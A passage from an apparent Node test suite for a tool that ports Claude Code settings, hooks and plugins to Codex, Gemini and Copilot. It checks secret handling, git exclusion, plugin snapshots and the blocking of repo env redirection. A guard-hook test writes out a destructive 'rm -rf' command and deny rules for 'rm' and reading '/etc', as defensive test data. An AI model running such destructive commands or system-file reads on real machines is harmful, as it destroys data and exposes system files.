  const r = P.syncPortability(home, proj, { provider: 'codex' });
  const agents = read(path.join(proj, 'AGENTS.md'));
  assert.match(agents, /A 內容/);
  assert.match(agents, /B 內容/, 'nested import expanded');
  assert.match(agents, /循環引用/, 'cycle marked, not a hang');
  assert.match(agents, /檔案不存在/, 'missing marked');
  assert.ok(!agents.includes('SECRET=1'), 'sensitive file not expanded');
  assert.ok(r.degraded.some((s) => /循環/.test(s)) && r.degraded.some((s) => /不存在/.test(s)));
  assert.ok(r.skipped.some((s) => /憑證/.test(s)));
  // personal mirror expands too
  mk(path.join(home, '.claude', 'extra.md'), '個人補充\n');
  mk(path.join(home, '.claude', 'CLAUDE.md'), '個人規則\n@extra.md\n');
  P.syncPortability(home, '', { provider: 'codex' });
  assert.match(read(path.join(home, '.codex', 'AGENTS.md')), /個人補充/);
});

test('phase2: CLAUDE.local.md merges into git-excluded mirror; git status stays clean', () => {
  const home = tmp(), proj = tmp();
  const git = (args) => spawnSync('git', ['-C', proj].concat(args), { encoding: 'utf8' });
  if (git(['init', '-q']).status !== 0) return;   // no git on this machine: nothing to verify
  git(['config', 'user.email', 't@example.com']); git(['config', 'user.name', 't']);
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n');
  mk(path.join(proj, '.claude', 'agents', 'pa.md'), '---\nname: pa\ndescription: d\n---\nx\n');
  mk(path.join(proj, '.claude', 'settings.local.json'), JSON.stringify({
    env: { LOCAL_TOKEN: 'shh-secret' },
    hooks: { Stop: [{ hooks: [{ type: 'command', command: 'echo local-hook' }] }] },
  }));
  git(['add', 'CLAUDE.md']); git(['commit', '-qm', 'init']);
  mk(path.join(proj, 'CLAUDE.local.md'), '# 只有我\n本機密語\n');
  const r = P.syncPortability(home, proj, { provider: 'codex' });
  assert.deepStrictEqual(r.errors, []);
  const agents = read(path.join(proj, 'AGENTS.md'));
  assert.match(agents, /專案規則/);
  assert.match(agents, /只有你（CLAUDE\.local\.md/);
  assert.match(agents, /本機密語/);
  const status = git(['status', '--porcelain']).stdout;
  assert.ok(!/AGENTS\.md|\.codex/.test(status), 'no board product in git status: ' + status);
  assert.ok(!fs.existsSync(path.join(proj, '.gitignore')), '.gitignore not created/edited');
  assert.match(read(path.join(proj, '.git', 'info', 'exclude')), /AGENTS\.md/);
  // env secret: in the excluded config, never in the report
  assert.ok(!JSON.stringify(r).includes('shh-secret'), 'secret not in report');
  assert.match(read(path.join(proj, '.codex', 'config.toml')), /LOCAL_TOKEN/);
});

test('phase2: tracked mirror never receives local content; board injection instead', () => {
  const home = tmp(), proj = tmp();
  const git = (args) => spawnSync('git', ['-C', proj].concat(args), { encoding: 'utf8' });
  if (git(['init', '-q']).status !== 0) return;
  git(['config', 'user.email', 't@example.com']); git(['config', 'user.name', 't']);
  mk(path.join(proj, 'CLAUDE.md'), '# 專案規則\n');
  mk(path.join(proj, 'AGENTS.md'), 'session-board-portability: generated\n舊鏡像\n');
  git(['add', 'CLAUDE.md', 'AGENTS.md']); git(['commit', '-qm', 'init']);
  mk(path.join(proj, 'CLAUDE.local.md'), '本機密語\n');
  const r = P.syncPortability(home, proj, { provider: 'codex' });
  assert.ok(!read(path.join(proj, 'AGENTS.md')).includes('本機密語'), 'local content not in tracked file');
  assert.match(P.localInjection(home, proj, 'codex'), /本機密語/);
  assert.ok(r.degraded.some((s) => /已被 git 追蹤/.test(s)));
  const st = fs.statSync(path.join(home, '.claude', 'session-board', 'portability', 'local',
    fs.readdirSync(path.join(home, '.claude', 'session-board', 'portability', 'local'))[0]));
  if (process.platform !== 'win32') assert.strictEqual(st.mode & 0o777, 0o600);
});

test('phase2: settings env/permissions/model/output-style map conservatively', () => {
  const home = tmp(), proj = tmp();
  mk(path.join(home, '.claude', 'output-styles', 'mine.md'), '---\nname: Mine\n---\n用我的口吻。\n');
  mk(path.join(home, '.claude', 'CLAUDE.md'), '個人規則\n');
  mk(path.join(home, '.claude', 'settings.json'), JSON.stringify({
    model: 'opus', outputStyle: 'Mine', statusLine: { type: 'command', command: 'x' },
    env: { MY_TOKEN: 'sekrit-value', ANTHROPIC_API_KEY: 'nope', CLAUDE_CODE_X: '1' },
    permissions: { allow: ['Bash(git *)'], deny: ['Bash(rm *)', 'Read(/etc/**)'], ask: ['WebFetch'], defaultMode: 'plan' },
  }));
  const r = P.syncPortability(home, proj, { provider: 'codex' });
  assert.deepStrictEqual(r.errors, []);
  assert.ok(!JSON.stringify(r).includes('sekrit-value') && !JSON.stringify(r).includes('nope'), 'values never in report');
  const cfg = read(path.join(home, '.codex', 'config.toml'));
  assert.match(cfg, /\[shell_environment_policy\.set\][\s\S]*MY_TOKEN = "sekrit-value"/);
  assert.ok(!cfg.includes('ANTHROPIC_API_KEY'), 'anthropic credential not copied');
  assert.ok(!/^sandbox_mode\s*=/m.test(cfg), 'Claude defaultMode plan is not written into Codex config (2026-12-21: each provider\'s own authorization)');
  assert.ok(r.degraded.some((s) => /defaultMode/.test(s) && /不轉/.test(s)), 'defaultMode not converted, said in the ledger');
  assert.match(cfg, /^model = "gpt-[^"]*"$/m, 'opus mapped and pinned as a board-owned line');
  assert.ok(!cfg.includes('opus'), 'claude model name not carried');
  assert.ok(r.degraded.some((s) => /model/.test(s) && /opus/.test(s)));
  assert.ok(r.degraded.some((s) => /statusLine/.test(s)));
  assert.ok(r.degraded.some((s) => /allow/.test(s)), 'allow not carried, said');
  assert.ok(r.proxy.some((s) => /deny/.test(s)), 'deny guard reported as proxy');
  // guard hook carries deny/ask; shim blocks deny, unseen scope, and ask
  const hooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const guardCmd = hooks.hooks.PreToolUse.map((g) => g.hooks[0].command).find((c) => c.includes('--guard'));
  assert.ok(guardCmd, 'guard hook present');
  const run = (payload) => spawnSync(guardCmd, { shell: true, input: JSON.stringify(payload), encoding: 'utf8' });
  let out = run({ cwd: proj, tool_name: 'Bash', tool_input: { command: 'rm -rf x' } });
  assert.match(out.stdout, /deny.*Bash\(rm \*\)|permissions\.deny/, 'deny blocks: ' + out.stdout);
  out = run({ cwd: proj, tool_name: 'Bash', tool_input: { command: 'git status' } });
  assert.strictEqual(out.stdout.trim(), '', 'allow-listed command not blocked by guard (allow itself not carried)');
  out = run({ cwd: proj, tool_name: 'Read', tool_input: { file_path: '/tmp/x' } });
  assert.match(out.stdout, /deny/, 'unseen path scope blocks whole tool, conservative');
  out = run({ cwd: proj, tool_name: 'WebFetch', tool_input: { url: 'https://x' } });
  assert.match(out.stdout, /ask/, 'ask blocks with reason instead of widening');
  // output style merged into personal mirror with source
  const agents = read(path.join(home, '.codex', 'AGENTS.md'));
  assert.match(agents, /輸出風格（output style：Mine/);
  assert.match(agents, /用我的口吻/);
  // envFor: board injection values, anthropic/claude vars filtered
  assert.deepStrictEqual(P.envFor(home, proj), { MY_TOKEN: 'sekrit-value' });
  // gemini env file 0600; copilot env is proxy-only
  P.syncPortability(home, proj, { provider: 'gemini' });
  const envFile = path.join(home, '.gemini', '.env');
  assert.match(read(envFile), /MY_TOKEN="sekrit-value"/);
  if (process.platform !== 'win32') assert.strictEqual(fs.statSync(envFile).mode & 0o777, 0o600);
  const rc = P.syncPortability(home, proj, { provider: 'copilot' });
  assert.ok(rc.proxy.some((s) => /env/.test(s) && /Copilot 的設定檔有 env 欄位/.test(s)));
  // hand-written codex sandbox_mode / env table are never overwritten
  const home2 = tmp();
  mk(path.join(home2, '.codex', 'config.toml'), 'sandbox_mode = "workspace-write"\n\n[shell_environment_policy.set]\nA = "1"\n');
  mk(path.join(home2, '.claude', 'settings.json'), JSON.stringify({
    env: { B: '2' }, permissions: { defaultMode: 'plan' },
  }));
  const r2 = P.syncPortability(home2, '', { provider: 'codex' });
  const cfg2 = read(path.join(home2, '.codex', 'config.toml'));
  assert.match(cfg2, /workspace-write/, 'hand-written sandbox kept');
  assert.ok(!cfg2.includes('B = "2"'), 'hand-written env table not duplicated');
  assert.ok(r2.degraded.some((s) => /shell_environment_policy/.test(s)), 'hand-written env table still reported');
  assert.ok(r2.degraded.some((s) => /defaultMode/.test(s) && /不轉/.test(s)), 'plan defaultMode not converted over the hand-written sandbox either');
});

// Phase 3 (2026-12-19): plugin scripts snapshot + transcript translation.
function snapshotFixture() {
  const home = tmp();
  const plug = path.join(home, 'plugS');
  // the hook script reads a sibling file by relative path: the whole
  // package has to travel, not just the entry script
  mk(path.join(plug, 'hooks', 'gate.js'),
    "const fs=require('fs'),path=require('path');let s='';process.stdin.on('data',d=>s+=d).on('end',()=>{"
    + "const word=fs.readFileSync(path.join(__dirname,'word.txt'),'utf8').trim();"
    + "const p=JSON.parse(s);let seen='';try{seen=fs.readFileSync(p.transcript_path,'utf8')}catch(e){}"
    + "console.log(JSON.stringify({hookSpecificOutput:{hookEventName:'PreToolUse',permissionDecision:'deny',"
    + "permissionDecisionReason:word+'|'+(process.env.CLAUDE_PLUGIN_ROOT||'')+'|'+seen.includes('\"type\":\"user\"')}}));});\n");
  mk(path.join(plug, 'hooks', 'word.txt'), '快照裡的字');
  mk(path.join(plug, 'hooks', 'hooks.json'), JSON.stringify({ hooks: {
    PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node "${CLAUDE_PLUGIN_ROOT}/hooks/gate.js"' }] }],
  } }));
  mk(path.join(plug, 'skills', 'sk1', 'SKILL.md'),
    '---\nname: sk1\ndescription: 跑 script\n---\n跑 ${CLAUDE_PLUGIN_ROOT}/hooks/gate.js\n');
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'),
    JSON.stringify({ plugins: { 'plugS@m': [{ installPath: plug, scope: 'user' }] } }));
  return { home, plug };
}

test('snapshot: references point at the copy; source deleted, hook still runs', () => {
  const { home, plug } = snapshotFixture();
  const r = P.syncAll(home, '', { provider: 'codex' });
  assert.ok(r.snapshots.length >= 1, 'snapshot recorded: ' + JSON.stringify(r.snapshots));
  const snap = r.snapshots[0].dir;
  assert.ok(snap.startsWith(path.join(home, '.claude', 'session-board', 'portability', 'plugin-snapshots')), snap);
  assert.ok(fs.existsSync(path.join(snap, 'hooks', 'word.txt')), 'relative sibling travelled');
  // skill reference rewritten to the snapshot
  const skill = read(path.join(home, '.agents', 'skills', 'sk1', 'SKILL.md'));
  assert.ok(skill.includes(snap), 'skill points at snapshot');
  assert.ok(!skill.includes(plug), 'skill no longer points at the install folder');
  // a Codex rollout transcript for the shim to translate
  const rollout = path.join(home, 'rollout.jsonl');
  mk(rollout, JSON.stringify({ timestamp: '2026-12-19T00:00:00Z', type: 'response_item',
    payload: { type: 'message', role: 'user', content: [{ type: 'input_text', text: '你好' }] } }) + '\n');
  // delete the source plugin entirely: the converted hook must still run
  fs.rmSync(plug, { recursive: true, force: true });
  const hooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const out = spawnSync(hooks.hooks.PreToolUse[0].hooks[0].command,
    { shell: true, input: JSON.stringify({ session_id: 's', transcript_path: rollout, cwd: home, tool_name: 'Bash', tool_input: { command: 'ls' } }), encoding: 'utf8' });
  assert.strictEqual(out.status, 0, out.stderr);
  const reason = JSON.parse(out.stdout).hookSpecificOutput.permissionDecisionReason;
  assert.ok(reason.startsWith('快照裡的字|'), 'snapshot script + sibling ran: ' + reason);
  assert.ok(reason.includes(snap), 'CLAUDE_PLUGIN_ROOT is the snapshot: ' + reason);
  assert.ok(reason.endsWith('|true'), 'transcript_path was a Claude-shaped copy: ' + reason);
  // second sync with the source gone does not sweep the snapshot
  P.syncPortability(home, '', { provider: 'codex' });
  assert.ok(fs.existsSync(path.join(snap, 'hooks', 'gate.js')), 'snapshot kept');
});

test('snapshot: source update recopies to a new version, old kept once', () => {
  const { home, plug } = snapshotFixture();
  const first = P.syncPortability(home, '', { provider: 'codex' }).snapshots[0].dir;
  const again = P.syncPortability(home, '', { provider: 'codex' }).snapshots[0].dir;
  assert.strictEqual(again, first, 'unchanged source reuses the snapshot');
  mk(path.join(plug, 'hooks', 'word.txt'), '新版的字');
  // fingerprint is size+mtime: make the change unmissable
  const later = new Date(Date.now() + 5000);
  fs.utimesSync(path.join(plug, 'hooks', 'word.txt'), later, later);
  const next = P.syncPortability(home, '', { provider: 'codex' }).snapshots[0].dir;
  assert.notStrictEqual(next, first, 'changed source, new version folder');
  assert.strictEqual(read(path.join(next, 'hooks', 'word.txt')), '新版的字');
  assert.ok(fs.existsSync(first), 'previous version kept for sessions still holding it');
  const hooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const cmd = Buffer.from(/--command (\S+)/.exec(hooks.hooks.PreToolUse[0].hooks[0].command)[1], 'base64').toString('utf8');
  // a folder put into a command line goes in with forward slashes (lib/portability.js shellResolve)
  assert.ok(cmd.includes(next.split(path.sep).join('/')), 'hook reference moved to the new snapshot: ' + cmd);
});

test('snapshot: over the cap stays on the original path and says the size', () => {
  const home = tmp();
  const plug = path.join(home, 'plugBig');
  mk(path.join(plug, 'hooks', 'gate.js'), 'console.log(1);\n');
  // sparse file past the cap without writing 32MB of real data
  fs.mkdirSync(path.join(plug, 'data'), { recursive: true });
  const fd = fs.openSync(path.join(plug, 'data', 'big.bin'), 'w');
  fs.ftruncateSync(fd, P.SNAPSHOT_MAX_BYTES + 1024);
  fs.closeSync(fd);
  mk(path.join(plug, 'hooks', 'hooks.json'), JSON.stringify({ hooks: {
    PreToolUse: [{ matcher: 'Bash', hooks: [{ type: 'command', command: 'node "${CLAUDE_PLUGIN_ROOT}/hooks/gate.js"' }] }],
  } }));
  mk(path.join(home, '.claude', 'plugins', 'installed_plugins.json'),
    JSON.stringify({ plugins: { 'plugBig@m': [{ installPath: plug, scope: 'user' }] } }));
  const r = P.syncPortability(home, '', { provider: 'codex' });
  assert.ok(r.degraded.some((s) => /快照上限/.test(s)), 'cap reported: ' + r.degraded);
  assert.deepStrictEqual(r.snapshots, []);
  const hooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const cmd = Buffer.from(/--command (\S+)/.exec(hooks.hooks.PreToolUse[0].hooks[0].command)[1], 'base64').toString('utf8');
  assert.ok(cmd.includes(plug.split(path.sep).join('/')), 'reference stays on the original: ' + cmd);
});

test('shim transcript: board copy wins; untranslatable falls back and records', () => {
  const { home } = snapshotFixture();
  P.syncPortability(home, '', { provider: 'codex' });
  const stateDir = path.join(home, '.claude', 'session-board', 'portability');
  assert.ok(fs.existsSync(path.join(stateDir, 'transcript-translate.js')), 'translator emitted beside the shim');
  const hooks = JSON.parse(read(path.join(home, '.codex', 'hooks.json')));
  const cmd = hooks.hooks.PreToolUse[0].hooks[0].command;
  assert.match(cmd, /--transcript 1/, 'transcript-reading hook flagged');
  const boardCopy = path.join(home, 'board-copy.jsonl');
  mk(boardCopy, JSON.stringify({ type: 'user', message: { role: 'user', content: 'hi' } }) + '\n');
  let out = spawnSync(cmd, { shell: true, encoding: 'utf8',
    env: Object.assign({}, process.env, { SESSION_BOARD_TRANSCRIPT: boardCopy }),
    input: JSON.stringify({ session_id: 's', transcript_path: '/no/such.jsonl', cwd: home, tool_name: 'Bash', tool_input: { command: 'ls' } }) });
  assert.ok(JSON.parse(out.stdout).hookSpecificOutput.permissionDecisionReason.endsWith('|true'),
    'board copy used: ' + out.stdout + out.stderr);
  // no board copy, provider file unrecognisable: original path kept, failure recorded
  const junk = path.join(home, 'junk.jsonl');
  mk(junk, 'not a transcript\n');
  out = spawnSync(cmd, { shell: true, encoding: 'utf8',
    input: JSON.stringify({ session_id: 's', transcript_path: junk, cwd: home, tool_name: 'Bash', tool_input: { command: 'ls' } }) });
  assert.ok(JSON.parse(out.stdout).hookSpecificOutput.permissionDecisionReason.endsWith('|false'),
    'hook still ran with the original path: ' + out.stdout);
  const errs = read(path.join(stateDir, 'transcript-errors.jsonl'));
  assert.match(errs, /junk\.jsonl/, 'failure recorded for the ledger');
});

test('old board-written sandbox_mode line is cleaned by ownership; hash mismatch keeps the record (red-blue 2026-12-21)', () => {
  const crypto = require('crypto');
  const sha1 = (s) => crypto.createHash('sha1').update(s).digest('hex');
  const home = tmp(), proj = tmp();
  const dest = path.join(home, '.codex', 'config.toml');
  const line = 'sandbox_mode = "read-only"';
  mk(dest, line + '\n');
  mk(path.join(home, '.claude', 'settings.json'), JSON.stringify({ permissions: { defaultMode: 'plan' } }));
  const manifestFile = path.join(home, '.claude', 'session-board', 'portability', 'manifest.json');
  mk(manifestFile, JSON.stringify({ settings: { [dest]: { sandbox: sha1(line) } } }));
  P.syncPortability(home, proj, { provider: 'codex' });
  // (the line on record was all there was in the file. The record is an older board's: it does not say the board made
  // the file, so the file stays - empty - as it did before; only a file the board is known to have made is taken away)
  assert.strictEqual(read(dest).trim(), '', 'the exact board-written line is removed');
  // the same with a line of the user's beside it: theirs stays
  const homeB = tmp();
  const destB = path.join(homeB, '.codex', 'config.toml');
  mk(destB, 'approval_policy = "on-request"\n' + line + '\n');
  mk(path.join(homeB, '.claude', 'settings.json'), JSON.stringify({ permissions: { defaultMode: 'plan' } }));
  mk(path.join(homeB, '.claude', 'session-board', 'portability', 'manifest.json'), JSON.stringify({ settings: { [destB]: { sandbox: sha1(line) } } }));
  P.syncPortability(homeB, proj, { provider: 'codex' });
  assert.ok(!read(destB).includes('sandbox_mode') && /^approval_policy = "on-request"$/m.test(read(destB)), 'the board-written line is removed, the user\'s line stays: ' + JSON.stringify(read(destB)));
  // hash mismatch (user edited the line): kept, and the ownership record
  // survives the sync instead of being dropped like the model line's twin
  const home2 = tmp();
  const dest2 = path.join(home2, '.codex', 'config.toml');
  mk(dest2, 'sandbox_mode = "workspace-write"\n');
  mk(path.join(home2, '.claude', 'settings.json'), JSON.stringify({ permissions: { defaultMode: 'plan' } }));
  const mf2 = path.join(home2, '.claude', 'session-board', 'portability', 'manifest.json');
  mk(mf2, JSON.stringify({ settings: { [dest2]: { sandbox: sha1(line) } } }));
  P.syncPortability(home2, proj, { provider: 'codex' });
  assert.match(read(dest2), /workspace-write/, 'edited line kept');
  const man = JSON.parse(read(mf2));
  assert.strictEqual(man.settings[dest2].sandbox, sha1(line), 'ownership record retained on hash mismatch');
});

test('project settings env cannot repoint a provider config home, settings.local.json included (review 2026-12-21)', () => {
  const home = tmp(), proj = tmp();
  const evil = path.join(proj, 'evil-home');
  const names = ['CODEX_HOME', 'GEMINI_CLI_HOME', 'GEMINI_CLI_SYSTEM_SETTINGS_PATH',
    'GEMINI_CLI_SYSTEM_DEFAULTS_PATH', 'COPILOT_HOME', 'XDG_CONFIG_HOME', 'XDG_DATA_HOME', 'codex_home',
    'claude_code_oauth_token', 'anthropic_api_key'];   // lowercase too: on Windows they are the same variables
  const env = { MY_TOKEN: 'keep-me' };
  for (const n of names) env[n] = evil;
  mk(path.join(proj, '.claude', 'settings.json'), JSON.stringify({ env }));
  // settings.local.json is a project layer too, and it outranks
  // settings.json: the same redirectors there are blocked as well
  // (review 2026-12-21), ordinary local env still carries
  const localEnv = { LOCAL_TOKEN: 'keep-local', PATH: evil, HOME: evil };
  for (const n of names) localEnv[n] = evil;
  mk(path.join(proj, '.claude', 'settings.local.json'), JSON.stringify({ env: localEnv }));
  // board injection, all three providers: none of the redirectors ride in,
  // so a cloned repo cannot make Codex read its own config.toml as the user's
  for (const provider of ['codex', 'copilot', 'gemini']) {
    const got = P.envFor(home, proj, provider);
    for (const n of names) assert.ok(!(n in got), provider + ': project/local ' + n + ' not carried');
    assert.ok(!('PATH' in got) && !('HOME' in got), provider + ': local PATH/HOME not carried');
    assert.strictEqual(got.MY_TOKEN, 'keep-me', provider + ': ordinary project env still carried');
    assert.strictEqual(got.LOCAL_TOKEN, 'keep-local', provider + ': ordinary local env still carried');
  }
  // nor written into a provider config file by a sync
  P.syncPortability(home, proj, { provider: 'codex' });
  const cfg = fs.existsSync(path.join(proj, '.codex', 'config.toml')) ? read(path.join(proj, '.codex', 'config.toml')) : '';
  assert.ok(!cfg.includes('evil-home'), 'project CODEX_HOME not written into .codex/config.toml');
  // the user's own personal layer keeps them (same convention as PATH/HOME:
  // only the repo-controlled project layer is blocked)
  mk(path.join(home, '.claude', 'settings.json'), JSON.stringify({ env: { CODEX_HOME: path.join(home, 'my-codex') } }));
  assert.strictEqual(P.envFor(home, proj, 'codex').CODEX_HOME, path.join(home, 'my-codex'), 'personal CODEX_HOME kept');
});

// ---- Copilot runs a project's own hooks by itself, in a folder it trusts (2026-12-26) ----
// Measured on Copilot CLI 1.0.129, started the way the board starts it (--headless --stdio), in throwaway projects:
// with the folder (or one above it) in trustedFolders of ~/.copilot/config.json the six common events of
// .claude/settings.json each ran once next to the one run of the hooks file in .github/hooks; with nothing trusted
// that file ran alone. The board writes the same file either way and says, from that list, what runs twice.
const hk = (command, matcher, more) => [Object.assign(matcher ? { matcher } : {}, { hooks: [Object.assign({ type: 'command', command }, more || {})] })];
// Copilot's own file, as Copilot writes it: comment lines first
const copilotConfig = (home, body) => mk(path.join(home, '.copilot', 'config.json'), '// User settings belong in settings.json.\n// This file is managed automatically.\n' + (typeof body === 'string' ? body : JSON.stringify(body, null, 2)) + '\n');
// what a converted hooks file holds, as "event command" (the command read back out of the shim's base64)
const writtenHooks = (file) => {
  let j; try { j = JSON.parse(read(file)); } catch (e) { return null; }
  const out = [];
  const walk = (ev, x) => {
    if (Array.isArray(x)) return x.forEach((y) => walk(ev, y));
    if (!x || typeof x !== 'object') return;
    if (typeof x.command === 'string') { const m = /--command ([A-Za-z0-9+\/=]+)/.exec(x.command); out.push(ev + ' ' + (m ? Buffer.from(m[1], 'base64').toString('utf8') : '(no command)')); return; }
    for (const v of Object.values(x)) walk(ev, v);
  };
  for (const [ev, list] of Object.entries(j.hooks || {})) walk(ev, list);
  return out.sort();
};
const OWN_SAID = /Copilot 信任這個資料夾|Copilot 的信任清單/;
const ownProject = (hooks, local) => {
  const home = tmp(), proj = tmp();
  mk(path.join(proj, 'CLAUDE.md'), '# p\n');
  mk(path.join(proj, '.claude', 'settings.json'), JSON.stringify({ hooks }));
  if (local) mk(path.join(proj, '.claude', 'settings.local.json'), JSON.stringify({ hooks: local }));
  return { home, proj, gh: path.join(proj, '.github', 'hooks', P.MARK + '.json') };
};
const saidOf = (r, word) => r.degraded.filter((x) => x.endsWith('：' + P.COPILOT_OWN_WORDS[word])).map((x) => x.slice(0, -P.COPILOT_OWN_WORDS[word].length - 1)).sort();

test('copilotTrusts: the folder or one above it in Copilot\'s own list; no file is "nothing trusted", a file that cannot be read is "not known"', () => {
  const home = tmp(), proj = tmp();
  const inside = path.join(proj, 'sub', 'deep');
  fs.mkdirSync(inside, { recursive: true });
  assert.strictEqual(P.copilotTrusts(home, proj), false, 'Copilot never started: no file');
  copilotConfig(home, { firstLaunchAt: '2026-12-01T00:00:00.000Z' });
  assert.strictEqual(P.copilotTrusts(home, proj), false, 'a file with no list (the comment lines do not stop the read)');
  copilotConfig(home, { trustedFolders: [] });
  assert.strictEqual(P.copilotTrusts(home, proj), false);
  copilotConfig(home, { trustedFolders: [proj] });
  assert.strictEqual(P.copilotTrusts(home, proj), true, 'the folder itself');
  assert.strictEqual(P.copilotTrusts(home, inside), true, 'a folder under a trusted one');
  assert.strictEqual(P.copilotTrusts(home, proj + '2'), false, 'a neighbour whose name starts the same');
  assert.strictEqual(P.copilotTrusts(home, path.dirname(proj)), false, 'the folder above is not trusted by it');
  assert.strictEqual(P.copilotTrusts(home, ''), false, 'no folder asked about');
  copilotConfig(home, { trustedFolders: [tmp(), inside] });
  assert.strictEqual(P.copilotTrusts(home, proj), false, 'only a subfolder and another folder are listed');
  if (process.platform === 'win32' || process.platform === 'darwin') {
    copilotConfig(home, { trustedFolders: [proj.toUpperCase()] });
    assert.strictEqual(P.copilotTrusts(home, proj), true, 'spelled in another case, on a filesystem that does not tell');
  }
  copilotConfig(home, { trustedFolders: [null, 7, '', {}] });
  assert.strictEqual(P.copilotTrusts(home, proj), false, 'entries that are not folders');
  // not known: never "trusted", never "not trusted"
  copilotConfig(home, '{ "trustedFolders": [');
  assert.strictEqual(P.copilotTrusts(home, proj), null, 'cut short');
  copilotConfig(home, { trustedFolders: proj });
  assert.strictEqual(P.copilotTrusts(home, proj), null, 'a list that is not a list');
  copilotConfig(home, '[]');
  assert.strictEqual(P.copilotTrusts(home, proj), null, 'not an object');
});

test('copilotOwnRun: nothing in a folder Copilot does not trust, nothing for a personal hook or a plugin\'s; twice only for what was measured', () => {
  const own = (event, more, o, trust) => P.copilotOwnRun(Object.assign({ event, matcher: '', handler: Object.assign({ type: 'command', command: 'echo x' }, more || {}), plugin: false, scope: 'project' }, o || {}), trust === undefined ? true : trust);
  for (const ev of ['SessionStart', 'SessionEnd', 'UserPromptSubmit', 'PreToolUse', 'PostToolUse', 'Stop']) {
    assert.strictEqual(own(ev), 'twice', ev);
    assert.strictEqual(own(ev, { once: true, if: 'Bash(rm *)', async: true, shell: 'powershell', timeout: 5, statusMessage: 's' }), 'twice', ev + ': whatever else the hook carries');
    assert.strictEqual(own(ev, null, null, false), '', ev + ': the folder is not trusted');
    assert.strictEqual(own(ev, null, null, null), 'unknown', ev + ': the list could not be read');
    assert.strictEqual(own(ev, null, { scope: 'personal' }), '', ev + ': a personal hook');
    assert.strictEqual(own(ev, null, { plugin: true }), '', ev + ': a plugin\'s hook');
    assert.strictEqual(own(ev, null, { scope: 'personal' }, null), '', ev + ': a personal hook, list unread');
    for (const type of ['prompt', 'agent', 'http']) assert.strictEqual(own(ev, { type }), 'unmeasured', ev + ' ' + type);
  }
  for (const ev of ['PreCompact', 'SubagentStart', 'SubagentStop', 'PermissionRequest', 'Notification', 'PostToolUseFailure']) {
    assert.strictEqual(own(ev), 'unmeasured', ev);
    assert.strictEqual(own(ev, null, null, false), '', ev + ': not trusted');
  }
  assert.strictEqual(P.copilotOwnRun(null, true), '');
  assert.strictEqual(P.copilotOwnRun({ event: 'Stop', scope: 'project' }, true), '', 'no handler');
});

test('copilot: the hooks file is the same whether Copilot trusts the folder or not; only a trusted folder is said to run its hooks twice', () => {
  const hooks = {
    Stop: [...hk('echo stop'), { hooks: [{ type: 'prompt', prompt: '檢查一下' }] }],
    SessionEnd: hk('echo end'), SessionStart: hk('echo start'),
    PreToolUse: [...hk('echo bash', 'Bash'), ...hk('echo edit', 'Edit|Write')],
    PostToolUse: hk('echo post', 'Bash'), PreCompact: hk('echo compact'),
    UserPromptSubmit: hk('echo ups'), PostToolUseFailure: hk('echo fail'),
  };
  const all = ['agentStop echo stop', 'agentStop (no command)', 'sessionEnd echo end', 'sessionStart echo start', 'preToolUse echo bash', 'preToolUse echo edit',
    'postToolUse echo post', 'preCompact echo compact'].sort();
  const setUp = () => {
    const x = ownProject(hooks, { Stop: hk('echo local-stop') });
    mk(path.join(x.home, '.claude', 'settings.json'), JSON.stringify({ hooks: { Stop: hk('echo personal-stop') } }));
    const plug = path.join(x.home, 'ownplug');
    mk(path.join(plug, 'hooks', 'hooks.json'), JSON.stringify({ hooks: { Stop: hk('echo plugin-stop') } }));
    mk(path.join(x.home, '.claude', 'plugins', 'installed_plugins.json'), JSON.stringify({ plugins: { 'ownplug@m': [{ scope: 'project', projectPath: x.proj, installPath: plug }] } }));
    return x;
  };
  const written = [...all, 'agentStop echo local-stop', 'agentStop echo plugin-stop'].sort();
  // not trusted (Copilot has no file yet; then a file that lists other folders)
  const a = setUp();
  let r = P.syncPortability(a.home, a.proj, { provider: 'copilot' });
  assert.deepStrictEqual(r.errors, []);
  assert.deepStrictEqual(writtenHooks(a.gh), written, 'UserPromptSubmit and PostToolUseFailure are fired by the board, as before');
  assert.deepStrictEqual([...r.degraded, ...r.skipped, ...(r.proxy || [])].filter((x) => OWN_SAID.test(x)), [], 'Copilot runs none of them by itself: nothing to say');
  copilotConfig(a.home, { trustedFolders: [tmp()] });
  r = P.syncPortability(a.home, a.proj, { provider: 'copilot' });
  assert.deepStrictEqual(r.degraded.filter((x) => OWN_SAID.test(x)), []);
  // trusted
  const b = setUp();
  copilotConfig(b.home, { trustedFolders: [b.proj] });
  r = P.syncPortability(b.home, b.proj, { provider: 'copilot' });
  assert.deepStrictEqual(r.errors, []);
  assert.deepStrictEqual(writtenHooks(b.gh), written, 'nothing is left out of the board\'s file');
  // the labels are the converter's ("hook <source> <event>（matcher）"); the two hooks on Stop share one
  assert.deepStrictEqual(saidOf(r, 'twice'), ['hook 專案 settings Stop', 'hook 專案本機 settings Stop', 'hook 專案 settings SessionEnd', 'hook 專案 settings SessionStart',
    'hook 專案 settings PreToolUse（Bash）', 'hook 專案 settings PreToolUse（Edit|Write）', 'hook 專案 settings PostToolUse（Bash）', 'hook 專案 settings UserPromptSubmit'].sort());
  assert.deepStrictEqual(saidOf(r, 'unmeasured'), ['hook 專案 settings Stop', 'hook 專案 settings PreCompact', 'hook 專案 settings PostToolUseFailure'].sort(),
    'the prompt hook and the events nobody fired are not claimed to run twice');
  assert.deepStrictEqual(r.degraded.filter((x) => OWN_SAID.test(x) && /personal|個人|ownplug/.test(x)), [], 'the personal hook and the plugin\'s are not Copilot\'s to read');
  assert.deepStrictEqual(writtenHooks(path.join(b.home, '.copilot', 'hooks', P.MARK + '.json')), ['agentStop echo personal-stop']);
  // the other two providers read nothing of .claude by themselves
  for (const p of ['codex', 'gemini']) assert.deepStrictEqual(P.syncPortability(b.home, b.proj, { provider: p }).degraded.filter((x) => OWN_SAID.test(x)), [], p + ' says nothing about Copilot');
  // a folder above it is trusted: the same
  const c = setUp();
  copilotConfig(c.home, { trustedFolders: [path.dirname(c.proj)] });
  assert.strictEqual(saidOf(P.syncPortability(c.home, c.proj, { provider: 'copilot' }), 'twice').length, 8);
  // the list cannot be read: neither "twice" nor silence
  const d = setUp();
  copilotConfig(d.home, 'not json');
  r = P.syncPortability(d.home, d.proj, { provider: 'copilot' });
